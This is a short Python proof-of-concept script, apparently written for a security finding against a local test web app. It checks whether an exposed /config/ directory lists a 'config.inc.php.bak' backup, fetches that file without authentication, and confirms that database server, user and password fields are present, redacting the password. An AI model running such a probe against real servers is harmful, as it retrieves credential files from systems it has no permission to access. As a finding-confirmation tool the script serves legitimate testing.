
import re
import requests
from urllib.parse import urljoin

BASE_URL = "http://127.0.0.1:8080"
SESSION = requests.Session()

# Check the publicly accessible configuration directory
directory_url = urljoin(BASE_URL, "/config/")
directory_response = SESSION.get(directory_url, timeout=10)

# Check whether the backup filename is exposed
backup_filename = "config.inc.php.bak"
directory_exposed = backup_filename in directory_response.text

# Request the backup configuration without authentication
backup_url = urljoin(BASE_URL, "/config/config.inc.php.bak")
backup_response = SESSION.get(backup_url, timeout=10)

# Check for expected configuration fields
required_fields = [
    "db_server",
    "db_database",
    "db_user",
    "db_password"
]

exposed_fields = [
    field for field in required_fields
    if re.search(r"\[\s*['\"]" + field + r"['\"]\s*\]", backup_response.text)
]

print("Exposed Backup Configuration PoC")
print("================================")
print(f"Directory HTTP Status: {directory_response.status_code}")
print(f"Backup HTTP Status: {backup_response.status_code}")
print(f"Backup filename publicly listed: {directory_exposed}")

if (
    directory_response.status_code == 200
    and directory_exposed
    and backup_response.status_code == 200
    and len(exposed_fields) == len(required_fields)
):
    print("\nFinding confirmed: exposed backup configuration.")
    print("Authentication required: No")
    print("Exposed configuration fields:")

    for field in exposed_fields:
        print(f"- {field}")

    print("Password value: [REDACTED]")
else:
    print("\nFinding not fully confirmed. Review the responses.")
    raise SystemExit(1)
